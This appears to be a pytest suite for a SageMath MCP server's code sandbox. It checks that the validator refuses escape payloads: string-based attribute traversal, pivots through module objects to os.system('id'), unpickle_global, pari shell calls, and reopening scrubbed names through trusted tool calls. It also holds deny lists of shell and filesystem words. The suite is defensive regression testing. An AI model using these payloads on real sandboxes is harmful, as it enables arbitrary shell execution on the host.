        validate_module(module, extra_allowed_names=frozenset({"__builtins__"}))


# --- String-based attribute traversal ------------------------------------------
# Every attribute rule this server has is enforced on the AST: the parent and the
# attribute name are both read out of the source. `operator.attrgetter` takes its
# path as a *runtime string*, so none of that machinery sees it, and Sage's
# namespace binds `sage` itself -- which made the whole module tree reachable.
#
# Confirmed against SageMath 10.9 before the fix, each of these worked:
#   operator.attrgetter("misc.persist.unpickle_global")(sage)  -> the real function
#   operator.attrgetter("__builtins__")(warnings)              -> the builtins dict
#   operator.attrgetter("__class__.__base__.__subclasses__")(1)()
#   operator.methodcaller("save", "/tmp/x")(matrix([[1, 2], [3, 4]]))  -> wrote it
# The first is arbitrary code execution; the second reaches __import__.

STRING_TRAVERSAL_PAYLOADS = [
    ("attrgetter-sage-tree", 'operator.attrgetter("misc.persist.unpickle_global")(sage)'),
    ("attrgetter-builtins", 'operator.attrgetter("__builtins__")(warnings)'),
    ("attrgetter-subclasses", 'operator.attrgetter("__class__.__base__.__subclasses__")(1)()'),
    ("methodcaller-save", 'operator.methodcaller("save", "/tmp/x")(matrix([[1, 2], [3, 4]]))'),
    ("itemgetter", 'operator.itemgetter(0)([1, 2])'),
    ("bare-attrgetter", 'attrgetter("__class__")(1)'),
    ("bare-methodcaller", 'methodcaller("save", "/tmp/x")(matrix([[1, 2]]))'),
]


@pytest.mark.parametrize(
    "code", [c for _, c in STRING_TRAVERSAL_PAYLOADS],
    ids=[i for i, _ in STRING_TRAVERSAL_PAYLOADS],
)
def test_string_based_attribute_traversal_is_refused(code: str) -> None:
    """No primitive may fetch an attribute by a name the AST cannot see.

    This is a class, not a list of names: any such primitive makes every
    attribute rule here decorative. The defence is that none is reachable.
    """
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(code))


@pytest.mark.parametrize("name", ["warnings", "pari", "oeis"])
def test_dangerous_modules_are_not_offered_to_callers(name: str) -> None:
    """`pari` ran a shell; `oeis` reached the network.

    `pari('system("id > /tmp/x")')` wrote a file as the container user -- the
    PARI *library* interface was never covered by the external-interface scrub
    that took `gp` and `maxima`, because it comes from `sage.libs.pari`.

    `operator` was in this list and has moved to the test below: it is now live
    in the namespace and offered by the allowlist, with every attribute of it
    refused except the arithmetic and comparison functions. The property that
    matters is unchanged and asserted there -- nothing that traverses by string
    is reachable through it.
    """
    from sagemath_mcp.allowlist import ALLOWED_CALLER_NAMES

    assert name not in ALLOWED_CALLER_NAMES, (
        f"{name!r} is offered to callers; it was proven to execute a shell, reach "
        f"the network or defeat the attribute rules"
    )
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(f"{name}.anything"))


def test_operator_is_a_subset_and_not_a_module() -> None:
    """What `operator` may be used for, and what it may not.

    It stays a forbidden attribute parent, so the default for anything reached
    through it is *refused*; a named list of arithmetic and comparison functions
    is let through one at a time. That keeps the shape of the original defence
    -- a future Python adding a dangerous function to `operator` is denied until
    someone reads it -- while `Poset((divisors(30), operator.le))` works, which
    is how a poset is built and which SageMath's own doctests do 206 times.
    """
    for allowed in ("operator.le", "operator.add(1, 2)", "sorted([2, 1], key=operator.neg)"):
        validate_module(ast.parse(allowed), code=allowed, policy=SECURITY_POLICY)

    for refused in (
        "operator.attrgetter",
        "operator.methodcaller",
        "operator.itemgetter",
        "operator.setitem",       # not dangerous, and not on the list either
        "operator.anything_new",  # the point: unlisted means refused
        "m = operator",           # the module object itself is not a value
        "operator",
    ):
        with pytest.raises(SecurityViolation):
            validate_module(ast.parse(refused), code=refused, policy=SECURITY_POLICY)


def test_no_module_object_exposes_a_getattr_primitive() -> None:
    """The structural claim, checked rather than asserted.

    Sage binds 22 module objects, `sage` among them, so a single string-path
    primitive anywhere reaches the entire tree. Instead of chasing modules, the
    rule is that the primitives themselves are unreachable -- and `getattr`,
    `setattr` and `vars` were already refused, which is why this only ever
    needed `operator` to be closed.
    """
    for primitive in ("getattr", "setattr", "vars", "globals", "eval", "exec", "compile"):
        with pytest.raises(SecurityViolation):
            validate_module(ast.parse(f"{primitive}(1)"))


def test_a_star_import_cannot_hand_a_caller_a_module_object() -> None:
    """Items 61 and 63. The curated `import *` feature (item 60) admitted two
    modules that re-export a module object -- `sage.modular.dims` exports
    `dirichlet` (the `sage.modular.dirichlet` module) and `real_roots` exports
    `time`.

    A bound module object is a pivot: `dirichlet.free_module_element.sage.env.os`
    reached the real `os` module, the validator's terminal-segment rule treated
    the terminal `os` under a caller-bound, non-allowlisted root as a benign
    method, and `alias.system('id')` ran a shell as the container user.
    Confirmed to escape before the fix -- the snippet returned ok and os.system
    wrote a file owned by uid 1001.

    Item 63 keeps the guarantee while restoring the mathematics: the module
    object is DROPPED from the screened names rather than failing the module, so
    `dims` is star-exportable again but `dirichlet` is not among the names it
    binds. The invariant asserted here is unchanged -- no caller ever binds a
    module object -- only the mechanism is.
    """
    pytest.importorskip("sage.all")
    import types

    from sagemath_mcp import _sage_worker
    from sagemath_mcp.star_exports import STAR_EXPORTS

    # No curated module hands a caller a module object -- the whole bug class.
    for module_name, names in STAR_EXPORTS.items():
        module = __import__(module_name, fromlist=["*"])
        for name in names:
            value = getattr(module, name, None)
            assert not isinstance(value, types.ModuleType), (
                f"{module_name} exports the module object {name!r}: a caller "
                f"can pivot through it to os/sys/subprocess"
            )

    # `dims` is admitted again, but the module object `dirichlet` was dropped
    # from what it binds -- present in the module, absent from the star.
    screened = scrub_catalog.star_export_screen("sage.modular.dims")
    assert screened is not None and "dirichlet" not in screened
    assert "sage.modular.dims" in STAR_EXPORTS
    assert "dirichlet" not in STAR_EXPORTS["sage.modular.dims"]

    # End to end: the reproducer is still refused, because the star import does
    # not bind `dirichlet` and the validator refuses the unoffered name.
    namespace = _sage_worker._build_namespace()
    reproducer = (
        "from sage.modular.dims import *\n"
        "_m = dirichlet.free_module_element.sage.env.os\n"
        "_m.system('id')"
    )
    result = _sage_worker._execute(
        reproducer, want_latex=False, capture_stdout=True,
        namespace=namespace, trusted=False,
    )
    assert result["ok"] is False


def test_a_module_dropped_star_import_still_computes() -> None:
    """Item 63's point: dropping the module object keeps the mathematics. The
    star import binds the real functions and runs, while the dropped module
    object stays unreachable."""
    pytest.importorskip("sage.all")
    from sagemath_mcp import _sage_worker

    namespace = _sage_worker._build_namespace()
    ok = _sage_worker._execute(
        "from sage.modular.dims import *\ndimension_cusp_forms(Gamma0(11), 2)",
        want_latex=False, capture_stdout=False, namespace=namespace, trusted=False,
    )
    assert ok["ok"] is True and ok["result"] == "1"

    # The dropped module object is not bound by the star import.
    refused = _sage_worker._execute(
        "from sage.modular.dims import *\ndirichlet",
        want_latex=False, capture_stdout=False, namespace=namespace, trusted=False,
    )
    assert refused["ok"] is False


# A terminal pure-module name (os, sys, ...) reached through a caller-bound root
# was the second half of the item 61 escape: the validator treated it as a benign
# `<object>.method` because the root was not on the allowlist. These never name a
# method, so the validator now refuses them wherever the root came from -- the
# defence-in-depth lock that does not depend on the star-export screen.
TERMINAL_MODULE_PIVOTS = [
    ("bound-root-os", "m = matrix([[1, 2], [3, 4]])\nm.os"),
    ("bound-root-sys", "v = vector([1, 2])\nv.sys"),
    ("bound-root-subprocess", "g = 1\ng.env.subprocess"),
    ("bound-root-persist", "p = 2\np.misc.persist"),
    ("bound-root-socket", "s = 3\ns.env.socket"),
    ("deep-chain-os", "d = 1\nd.a.b.sage.env.os"),
]


@pytest.mark.parametrize(
    ("case_id", "payload"), TERMINAL_MODULE_PIVOTS,
    ids=[c for c, _ in TERMINAL_MODULE_PIVOTS],
)
def test_a_terminal_module_name_is_refused_under_any_root(case_id: str, payload: str) -> None:
    """`<caller-bound>.os` is a module reference, not a method -- refuse it even
    though the root is not on the allowlist (item 61 defence in depth)."""
    with pytest.raises(SecurityViolation):
        _validate(payload)


# The five forbidden parents that ARE also real methods must keep working: the
# fix must close the module pivot without refusing ordinary mathematics.
DUAL_USE_METHODS_STILL_ALLOWED = [
    ("matrix-trace", "matrix([[1, 2], [3, 4]]).trace()"),
    ("expr-operator", "(x + y).operator()"),
    ("bound-var-trace", "M = matrix([[1, 2], [3, 4]])\nM.trace()"),
    ("allowlisted-root-operator", "pi.operator"),
]


@pytest.mark.parametrize(
    ("case_id", "payload"), DUAL_USE_METHODS_STILL_ALLOWED,
    ids=[c for c, _ in DUAL_USE_METHODS_STILL_ALLOWED],
)
def test_dual_use_methods_still_pass(case_id: str, payload: str) -> None:
    _validate(payload)


# --- Sage's own string-path primitives -----------------------------------------
# The `operator` round blocked Python's attrgetter/methodcaller and left Sage's
# equivalents in place, which is fixing the instance instead of the class. All
# three of these were confirmed against SageMath 10.9, each writing a real file:
#
#   attrcall('save', '/tmp/x')(matrix([[1, 2], [3, 4]]))
#   raw_getattr(M, 'save')(M, '/tmp/x')
#   getattr_debug(M, 'save')('/tmp/x')
#
# `getattr_debug` is a full getattr equivalent and reached
# `__class__.__base__.__subclasses__()` as well. `raw_getattr` bypasses the
# descriptor protocol, so it returns a descriptor rather than the class -- but
# it resolves methods, which is all a file write needs.

SAGE_STRING_PATH_PAYLOADS = [
    ("attrcall", "attrcall('save', '/tmp/x')(matrix([[1, 2], [3, 4]]))"),
    ("call-method", "call_method(matrix([[1, 2]]), 'save', '/tmp/x')"),
    ("attrcall-object", "AttrCallObject('save', ('/tmp/x',), {})(matrix([[1, 2]]))"),
    ("raw-getattr", "raw_getattr(matrix([[1, 2]]), 'save')"),
    ("getattr-debug", "getattr_debug(matrix([[1, 2]]), 'save')"),
    ("unpickle-override", "register_unpickle_override('os', 'system', int)"),
]


@pytest.mark.parametrize(
    "code", [c for _, c in SAGE_STRING_PATH_PAYLOADS],
    ids=[i for i, _ in SAGE_STRING_PATH_PAYLOADS],
)
def test_sage_string_path_primitives_are_refused(code: str) -> None:
    """Sage ships its own attrgetter, and it is not called attrgetter."""
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(code))


@pytest.mark.parametrize(
    "name", ["attrcall", "call_method", "AttrCallObject", "raw_getattr",
             "getattr_debug", "register_unpickle_override"],
)
def test_sage_string_path_primitives_are_not_offered(name: str) -> None:
    from sagemath_mcp.allowlist import ALLOWED_CALLER_NAMES

    assert name not in ALLOWED_CALLER_NAMES, (
        f"{name!r} resolves an attribute from a runtime string, which defeats every "
        f"attribute rule in security.py at once"
    )


def test_the_modules_that_define_attribute_plumbing_are_all_scrubbed() -> None:
    """The class, not the instance -- three rounds of the same finding.

    Blocking names one at a time has now missed `operator`, then Sage's
    `attrcall`, then `raw_getattr` and `getattr_debug`. Listing the *modules*
    that exist to resolve attributes by name means a helper a future SageMath
    adds to one of them is scrubbed on arrival rather than found by probing.

    The source scan that would otherwise catch these cannot: 807 of the 1902
    allowlisted names are compiled Cython with no readable source, and
    `attrcall` is one of them.
    """
    from sagemath_mcp.scrub_catalog import DANGEROUS_SAGE_MODULES

    for module in ("sage.misc.call", "sage.cpython.getattr", "sage.cpython.debug"):
        assert module in DANGEROUS_SAGE_MODULES, (
            f"{module} defines attribute-by-name plumbing and must be scrubbed wholesale"
        )


# Methods on objects from allowlisted factories whose names collide with a
# capability word but are ordinary mathematics: removing loops from a graph,
# the open interval of a poset, a modular form's system of eigenvalues. Checked
# once against SageMath 10.9 so that anything new has to be looked at.
_MATHEMATICAL_COLLISIONS = frozenset({
    # Unmasked when the shell/filesystem sweep below started resolving lazy
    # imports. The guard had been reading unresolved LazyImport objects for
    # these names and seeing nothing -- the same blind spot that let
    # `maxima_calculus` stay offered, in a third place. Every one is
    # mathematics: epsilon transitions come out of an automaton, a species has
    # an algebraic equation system, and a RealSet is open or closed.
    "Automaton.remove_epsilon_transitions",
    "CombinatorialSpecies.algebraic_equation_system",
    "FiniteStateMachine.remove_epsilon_transitions",
    "RealSet_with_category.closed_open",
    "RealSet_with_category.is_open",
    "RealSet_with_category.open",
    "RealSet_with_category.open_closed",
    "RealSet_with_category.unbounded_above_open",
    "RealSet_with_category.unbounded_below_open",
    "Transducer.remove_epsilon_transitions",
    "RootedTrees_all_with_category.element_class.remove",
    "BipartiteGraph.remove_loops",
    "BipartiteGraph.remove_multiple_edges",
    "BooleanPolynomialRing.remove_var",
    "BraidGroup_class_with_category.rewriting_system",
    "BraidGroup_class_with_category.set_confluent_rewriting_system",
    "ConvexRationalPolyhedralCone.is_open",
    "ConvexRationalPolyhedralCone.is_relatively_open",
    "CubeGroup_with_category.strong_generating_system",
    "CubicBraidGroup_with_category.rewriting_system",
    "CubicBraidGroup_with_category.set_confluent_rewriting_system",
    "CuspidalSubmodule_level1_Q_with_category.system_of_eigenvalues",
    "DiGraph.remove_loops",
    "DiGraph.remove_multiple_edges",
    "DynkinDiagram_class.remove_loops",
    "DynkinDiagram_class.remove_multiple_edges",
    "DynkinDiagram_class.root_system",
    "EisensteinSubmodule_g0_Q_with_category.system_of_eigenvalues",
    "FiniteJoinSemilattice_with_category.open_interval",
    "FiniteLatticePoset_with_category.open_interval",
    "FiniteMeetSemilattice_with_category.open_interval",
    "FinitePoset_with_category.open_interval",
    "Graph.remove_loops",
    "Graph.remove_multiple_edges",
    "IntegerListsLex_with_category.backend_class",
    "KleinFourGroup_with_category.strong_generating_system",
    "ModularFormsAmbient_g0_Q_with_category.system_of_eigenvalues",
    "ModularSymbolsAmbient_wt2_g0_with_category.compact_system_of_eigenvalues",
    "ModularSymbolsAmbient_wt2_g0_with_category.system_of_eigenvalues",
    "OrderedTrees_all_with_category.element_class.remove",
    "Polyhedra_ZZ_ppl_with_category.element_class.backend",
    "Polyhedra_ZZ_ppl_with_category.element_class.is_open",
    "Polyhedra_ZZ_ppl_with_category.element_class.is_relatively_open",
    "PolyhedralComplex.remove_cell",
    "QuaternionGroup_with_category.strong_generating_system",
    "SimplicialComplex_with_category.remove_face",
    "SimplicialComplex_with_category.remove_faces",
    "list.remove",
})


def test_no_allowlisted_factory_hands_back_a_dangerous_object() -> None:
    """The allowlist governs *names*; an object's methods escape it entirely.

    Once caller code holds an object, only the attribute rules apply to what it
    can call on it -- so an allowlisted factory returning a rich object is a
    route past the name check that no name check can see.

    The first version of this test skipped classes and anything whose signature
    had parameters, which quietly excluded 225 factories that are perfectly
    callable with no arguments -- every optional-argument constructor in Sage.
    Reviewing the guard rather than trusting its pass found
    `graphs.PetersenGraph().write_to_eps(path)` writing a caller-chosen file,
    which is why `write` is now a forbidden attribute prefix. The lesson is that
    a security test's exclusions deserve the same scrutiny as the code.

    Danger words are matched against underscore-separated *segments*, not as
    substrings: `truncate` contains "run", `is_shellable` contains "shell" and
    `evaluation` contains "eval", and matching those made the report unreadable.
    What survives is mathematical vocabulary that genuinely collides --
    `remove_loops`, `open_interval`, `system_of_eigenvalues` -- so the check is
    against a baseline, and anything *new* fails.
    """
    import contextlib
    import inspect
    import io

    pytest.importorskip("sage.all")
    from sagemath_mcp._sage_worker import _build_namespace
    from sagemath_mcp.allowlist import ALLOWED_CALLER_NAMES

    namespace = _build_namespace()
    dangerous = frozenset({
        "system", "popen", "spawn", "exec", "eval", "compile", "import", "open",
        "write", "unlink", "remove", "rmtree", "chmod", "socket", "urlopen",
        "download", "fetch", "install", "backend", "shell", "run",
    })
    prefixes = SECURITY_POLICY.forbidden_attribute_prefixes

    found: set[str] = set()
    for name in sorted(ALLOWED_CALLER_NAMES):
        factory = namespace.get(name)
        if factory is None or not callable(factory):
            continue
        try:
            # Reading a signature resolves a lazy import, and some are broken in
            # a given Sage -- 10.9 raises AttributeError for
            # `is_ProductProjectiveSpaces` here, not at call time.
            parameters = tuple(inspect.signature(factory).parameters.values())
        except BaseException:
            continue
        callable_with_nothing = all(
            parameter.default is not inspect.Parameter.empty
            or parameter.kind in (
                inspect.Parameter.VAR_POSITIONAL, inspect.Parameter.VAR_KEYWORD
            )
            for parameter in parameters
        )
        if not callable_with_nothing:
            continue
        try:
            # license() and credits() print; keep the failure message readable.
            with contextlib.redirect_stdout(io.StringIO()):
                produced = factory()
        except BaseException:  # a factory that refuses to be called is fine
            continue
        try:
            attributes = dir(produced)
        except BaseException:
            continue
        for attribute in attributes:
            if attribute.startswith("_") or attribute.startswith(prefixes):
                continue
            if not (set(attribute.lower().split("_")) & dangerous):
                continue
            try:
                value = getattr(produced, attribute, None)
            except BaseException:
                continue
            if callable(value):
                found.add(f"{type(produced).__name__}.{attribute}")

    unexpected = sorted(found - _MATHEMATICAL_COLLISIONS)
    assert not unexpected, (
        "these allowlisted factories hand back objects with methods the name "
        f"allowlist cannot govern: {unexpected}. If it is mathematics whose name "
        f"merely collides with a capability word, add it to "
        f"_MATHEMATICAL_COLLISIONS; if it writes, spawns or fetches, block it."
    )

def test_a_binding_cannot_authorize_a_name_that_already_exists() -> None:
    """A binding authorizes a name the caller *creates*, not one already there.

    The hole, reproduced against a worker started with a custom
    `SAGEMATH_MCP_STARTUP` that preloads `smuggled`:

        smuggled()                              -> refused, correctly
        leaked = smuggled(); smuggled = None    -> **executed the preloaded object**

    `_bound_names` collects targets across the whole module without asking
    whether the assignment has run yet, so binding `smuggled` at the end
    authorized reading it at the start -- and at that point the name still holds
    the preloaded object. Splitting it across two calls worked too, with the
    binding in a statement that raised before assigning anything.

    The dunder case of this was closed in item 30 by refusing to record dunders.
    That was the same bug seen through a keyhole: the general rule is that a
    name which is live but not offered may not be authorized by anything.
    """
    module = ast.parse("leaked = smuggled(); smuggled = None; leaked")

    # Without the rule, the binding makes this pass.
    validate_module(module, extra_allowed_names=frozenset({"smuggled"}))

    with pytest.raises(SecurityViolation, match="not a name this server offers"):
        validate_module(
            module,
            extra_allowed_names=frozenset({"smuggled"}),
            withheld_names=frozenset({"smuggled"}),
        )


def test_withholding_does_not_disturb_ordinary_variables() -> None:
    """The rule must only bite names that are live and unoffered."""
    validate_module(
        ast.parse("total = 1\ntotal + 1"),
        withheld_names=frozenset({"smuggled"}),
    )
    # Shadowing an offered name is still fine: `x` is predefined and allowlisted.
    validate_module(ast.parse("x = 5\nx + 1"), withheld_names=frozenset({"smuggled"}))


def _is_dunder(name: str) -> bool:
    return name.startswith("__") and name.endswith("__")


def test_a_builtin_off_the_allowlist_is_withheld(pure_python_worker, monkeypatch) -> None:
    """Withholding has to reach the builtins, not only the namespace's own keys.

    The withheld snapshot was taken over the keys of the namespace dict. Builtins
    live one level down, in `ns["__builtins__"]`, so a builtin the allowlist does
    not offer was neither offered nor withheld, and a binding in a branch that
    never runs authorized reading it. Python 3.13 added two builtins that the
    3.12-generated allowlist does not name, and on 3.13 and 3.14

        if False:
            _IncompleteInputError = 1
        _IncompleteInputError                -> <class '_IncompleteInputError'>

    returned the real class, and the same for `PythonFinalizationError`. Both
    are harmless exception classes; the invariant is what broke. A builtin that
    a later Python adds is reachable the same way until the allowlist is
    regenerated on that Python. A stand-in name makes this fail on every
    interpreter, not only on 3.13 and later. (REVIEW_ACTIONS 110.)
    """
    import builtins

    worker = pure_python_worker
    monkeypatch.setattr(builtins, "smuggled_builtin", object(), raising=False)
    monkeypatch.setattr(worker, "_WITHHELD_NAMES", worker._WITHHELD_NAMES)

    namespace = worker._build_namespace()

    assert "smuggled_builtin" in namespace["__builtins__"], "premise: the builtin is live"
    assert "smuggled_builtin" in worker._WITHHELD_NAMES
    result = worker._execute(
        "if False:\n    smuggled_builtin = 1\nsmuggled_builtin",
        want_latex=False, capture_stdout=False, namespace=namespace,
    )
    assert not result["ok"], "a dead-branch binding authorized a builtin nobody offered"
    assert "not a name this server offers" in result["error"]["message"]


def test_a_reseal_keeps_withholding_the_builtins(pure_python_worker, monkeypatch) -> None:
    """Every specialised tool call reseals and re-takes the snapshot.

    A snapshot that covered the builtins at startup and dropped them at the
    first reseal would reopen the gap after any tool call.
    """
    import builtins

    worker = pure_python_worker
    monkeypatch.setattr(builtins, "smuggled_builtin", object(), raising=False)
    monkeypatch.setattr(worker, "_WITHHELD_NAMES", worker._WITHHELD_NAMES)

    namespace = worker._build_namespace()
    worker._reseal_namespace(namespace)

    assert "smuggled_builtin" in worker._WITHHELD_NAMES


def test_every_live_builtin_is_offered_or_withheld(pure_python_worker, monkeypatch) -> None:
    """The same invariant on the interpreter running the suite, unpatched.

    CI runs the unit suite on Python 3.12, 3.13 and 3.14. The allowlist is
    generated in the 3.12 Sage image, so on 3.13 and 3.14 this is the check that
    sees the builtins it does not name. The integration test that compares the
    allowlist with the namespace runs only where Sage is, which is 3.12 too.
    """
    worker = pure_python_worker
    monkeypatch.setattr(worker, "_WITHHELD_NAMES", worker._WITHHELD_NAMES)

    namespace = worker._build_namespace()

    loose = sorted(
        name for name in namespace["__builtins__"]
        if not _is_dunder(name)
        and name not in worker.ALLOWED_CALLER_NAMES
        and name not in worker._WITHHELD_NAMES
    )
    assert not loose, f"live builtins neither offered nor withheld: {loose}"


@pytest.mark.asyncio
async def test_a_trusted_tool_call_cannot_reopen_the_scrubbed_namespace() -> None:
    """The scrub must survive the prelude that undoes it.

    Confirmed as remote code execution against SageMath 10.9 before the fix.
    Three steps, and the middle one is *any* specialised tool at all:

        1.  if False: unpickle_global = 1          # dead binding, authorized
        2.  <calculate_expression, or any tool>    # prelude re-imports sage.all
        3.  unpickle_global('os', 'system')(...)   # wrote uid=1001(sage)

    The generated prelude runs `from sage.all import *` in the *same persistent
    namespace* as caller code, which restores every name the startup scrub had
    removed. `unpickle_global` is protected only by that scrub -- unlike
    `cython` or `pari`, which the AST rules refuse by name -- so it came back
    fully reachable, and a caller who had bound the name in dead code could read
    it.

    The namespace is therefore resealed after trusted execution rather than only
    at startup. A snapshot taken once cannot cover names that appear later.
    """
    from sagemath_mcp import _sage_worker

    namespace = {"__builtins__": {}}
    # Stand in for what `from sage.all import *` puts back.
    namespace["unpickle_global"] = lambda *a: "reopened"
    namespace["cython"] = lambda *a: "reopened"

    _sage_worker._reseal_namespace(namespace)

    assert "unpickle_global" not in namespace, (
        "a name the startup scrub removes must not survive a reseal"
    )
    assert "cython" not in namespace


@pytest.mark.asyncio
async def test_resealing_keeps_what_the_caller_built() -> None:
    """And it must not take the caller's own work with it."""
    from sagemath_mcp import _sage_worker

    namespace = {"__builtins__": {}, "total": 45, "my_helper": lambda: 1, "x": "symbol"}
    _sage_worker._reseal_namespace(namespace)

    assert namespace["total"] == 45
    assert "my_helper" in namespace
    assert "x" in namespace


@pytest.mark.parametrize(
    "generated,label",
    [
        ("dangerous_helper = 1\nraise ValueError('tool failed')", "raises"),
        ("dangerous_helper = 1\nraise KeyboardInterrupt()", "interrupted"),
        ("dangerous_helper = 1", "succeeds"),
    ],
)
def test_the_namespace_is_resealed_however_the_tool_call_ends(
    generated: str, label: str
) -> None:
    """Resealing on the success path only is resealing on the wrong path.

    A tool's generated code runs its prelude *first* and the computation after,
    so any tool call that fails has already repopulated the namespace by the
    time it raises. Sealing after a successful return left every failing call --
    a singular matrix, a bad bound, an interrupted computation -- holding the
    door open. Confirmed as remote code execution against 10.9 with a tool whose
    generated code divided by zero.

    So the reseal belongs in a `finally`, and this checks all three exits: a
    normal return, an exception, and a KeyboardInterrupt, which is a
    BaseException and would slip past an `except Exception` cleanup.
    """
    from sagemath_mcp import _sage_worker

    # A bare namespace, not _build_namespace(): without Sage the worker records
    # a startup error and returns before executing anything, which would make
    # this test pass while testing nothing.
    namespace: dict = {"__builtins__": _sage_worker._restricted_builtins()}
    # `dangerous_helper` stands in for a name `from sage.all import *` restores
    # mid-call: the generated code below binds it, exactly as the prelude would.
    original_list = scrub_catalog.DANGEROUS_SAGE_NAME_LIST
    original_error = _sage_worker._STARTUP_ERROR
    scrub_catalog.DANGEROUS_SAGE_NAME_LIST = frozenset({"dangerous_helper"})
    _sage_worker._STARTUP_ERROR = None
    try:
        _sage_worker._execute(
            generated, want_latex=False, capture_stdout=False,
            namespace=namespace, trusted=True,
        )
    except BaseException:  # the worker returns rather than raises, but be safe
        pass
    finally:
        scrub_catalog.DANGEROUS_SAGE_NAME_LIST = original_list
        _sage_worker._STARTUP_ERROR = original_error


    assert "dangerous_helper" not in namespace, (
        f"a tool call that {label} left a scrubbed name in the namespace"
    )


def test_pre_binding_a_name_does_not_hand_over_what_a_tool_later_builds() -> None:
    """A caller may not reserve a name for trusted code to fill.

    The reseal exempts caller-bound names from being withheld, so that a
    stateful session keeps working. A caller can exploit that ordering: bind the
    template's internals in dead code *first*, then call a tool, and the objects
    it builds arrive under names already marked as the caller's own.

    Demonstrated against 10.9 -- after `if False: _fig = 1` and a plot call,
    `_fig` was a live `matplotlib` Figure and `_buf` the BytesIO holding the
    PNG. No file write came of it (`print_png` is absent on the base canvas and
    `savefig` matches a forbidden prefix), so this is the invariant being wrong
    rather than a capability being reachable. It is still the wrong side of the
    invariant: a rich object from trusted code is not the caller's to hold.

    The rule: whatever trusted execution *introduces* is withheld, whether or
    not the caller had claimed the name. Diffing the namespace is safe used this
    way -- to distrust what appeared, not to trust it.
    """
    from sagemath_mcp import _sage_worker

    namespace = {"__builtins__": _sage_worker._restricted_builtins()}
    _sage_worker._CALLER_BOUND_NAMES.clear()
    _sage_worker._CALLER_BOUND_NAMES.add("_fig")   # claimed in dead code
    original = _sage_worker._STARTUP_ERROR
    _sage_worker._STARTUP_ERROR = None
    try:
        _sage_worker._execute(
            "_fig = 'a rich object the template built'",
            want_latex=False, capture_stdout=False, namespace=namespace, trusted=True,
        )
    finally:
        _sage_worker._STARTUP_ERROR = original

    assert "_fig" in _sage_worker._WITHHELD_NAMES, (
        "a name introduced by trusted code stayed readable because the caller "
        "had bound it first"
    )
    _sage_worker._CALLER_BOUND_NAMES.clear()


def test_trusted_code_overwriting_a_caller_name_takes_it_back() -> None:
    """Introducing a name is not the only way trusted code can own one.

    Item 41 withheld whatever *appeared* during trusted execution, by diffing
    the namespace keys. That misses the case where the name was already there:

        _fig = 5                  # the caller really creates it, successfully
        plot_expression(...)      # the template assigns _fig = <Figure>
        _fig                      # <Figure size 640x480 with 1 Axes>

    A key diff cannot see an overwrite, so the caller kept the claim and
    collected the object. The fix stops diffing for this and reads the trusted
    code's own AST instead: every name it binds is trusted-owned, whether that
    binding creates the name or replaces what the caller had. The diff is kept
    as well, because `from sage.all import *` binds names no AST walk enumerates.
    """
    from sagemath_mcp import _sage_worker

    namespace = {"__builtins__": _sage_worker._restricted_builtins(), "_fig": 5}
    _sage_worker._CALLER_BOUND_NAMES.clear()
    _sage_worker._CALLER_BOUND_NAMES.add("_fig")     # genuinely the caller's, until now
    original = _sage_worker._STARTUP_ERROR
    _sage_worker._STARTUP_ERROR = None
    try:
        _sage_worker._execute(
            "_fig = 'the object a template built'",
            want_latex=False, capture_stdout=False, namespace=namespace, trusted=True,
        )
    finally:
        _sage_worker._STARTUP_ERROR = original

    assert "_fig" not in _sage_worker._CALLER_BOUND_NAMES
    assert "_fig" in _sage_worker._WITHHELD_NAMES, (
        "trusted code overwrote a caller's name and the caller kept the claim"
    )
    _sage_worker._CALLER_BOUND_NAMES.clear()


# --- What the item-46 relaxations must NOT have opened ---------------------------
# Five names stopped being refused by the AST: `latex`, `operator` (in part), and
# the shadowing class -- `trace`, `sh`, `db`, `gap` and the CAS interface
# spellings as a caller's own identifier. Each was justified by something that
# has to stay true, so each of those things is asserted here.


@pytest.mark.parametrize(
    "label,payload",
    [
        # `latex` is readable again; the reason it may be is that the one method
        # of it that runs the toolchain is refused by an independent rule.
        ("latex.eval runs LaTeX", "latex.eval" "('\\\\LaTeX')"),
        # `operator` is live in the namespace now, so everything that made it
        # dangerous has to be refused one name at a time.
        ("attrgetter through operator", "operator.attrgetter('__class__')('')"),
        ("itemgetter through operator", "operator.itemgetter(0)([1])"),
        ("methodcaller through operator", "operator.methodcaller('mro')(int)"),
        ("the module object itself", "m = operator\nm.attrgetter('real')"),
        ("an unlisted operator function", "operator.setitem"),
        # `trace` and `sh` are no longer forbidden names, and the paths that made
        # them forbidden are cut where they actually live.
        ("shell through sage.misc.sh", "sage.misc.sh.sh('id')"),
        ("debugger through sage.misc.trace", "sage.misc.trace.trace('1+1')"),
        # The exemption for a caller's own root must not be claimable for `sage`,
        # which this server *does* offer -- item 37's trap, in a new place.
        ("sage claimed by a dead binding",
         "if False:\n    sage = 1\nsage.misc.sh.sh('id')"),
        ("sage claimed after the fact", "sage.misc.trace.trace('1+1')\nsage = 1"),
        # The CAS interfaces are gone from the namespace and off the allowlist,
        # which is the only reason their names could be released.
        ("gap unbound", "gap('2+2')"),
        ("maxima unbound", "maxima('2+2')"),
        ("db unbound", "db('x')"),
        ("trace unbound", "trace('1+1')"),
        ("sh unbound", "sh('id')"),
    ],
)
def test_the_item_46_relaxations_opened_nothing(label, payload) -> None:
    module = ast.parse(payload)
    with pytest.raises(SecurityViolation):
        validate_module(module, code=payload, policy=SECURITY_POLICY)


def test_a_forbidden_name_is_only_released_while_it_is_unreachable() -> None:
    """The argument the shadowing fix rests on, asserted rather than assumed.

    `db`, `gap`, `sh`, `trace` and the CAS spellings were released from the AST
    policy on one ground: the object is not there. The worker removes them by
    provenance and the generated allowlist does not offer them, so an unbound
    read is refused by deny-by-default and a caller's binding creates a fresh
    name holding their own value.

    If a Sage upgrade puts any of them back in the namespace before `make
    allowlist` is rerun, that ground disappears -- so the integration suite
    checks the namespace itself (test_the_released_names_are_absent_from_sage),
    and this checks the half that needs no Sage: none of them is offered.
    """
    from sagemath_mcp.allowlist import ALLOWED_CALLER_NAMES

    released = {
        "db", "sh", "trace", "edit", "detach",
        "gp", "maxima", "gap", "singular", "octave", "magma",
        "mathematica", "maple", "matlab", "macaulay2", "sage0",
    }
    offered = released & set(ALLOWED_CALLER_NAMES)
    assert not offered, (
        f"{sorted(offered)} is released from the AST policy AND offered by the "
        "allowlist -- one of the two has to change"
    )

    # And an unbound read of each is still refused, by deny-by-default.
    for name in sorted(released):
        with pytest.raises(SecurityViolation):
            validate_module(ast.parse(f"{name}(1)"), code=f"{name}(1)")


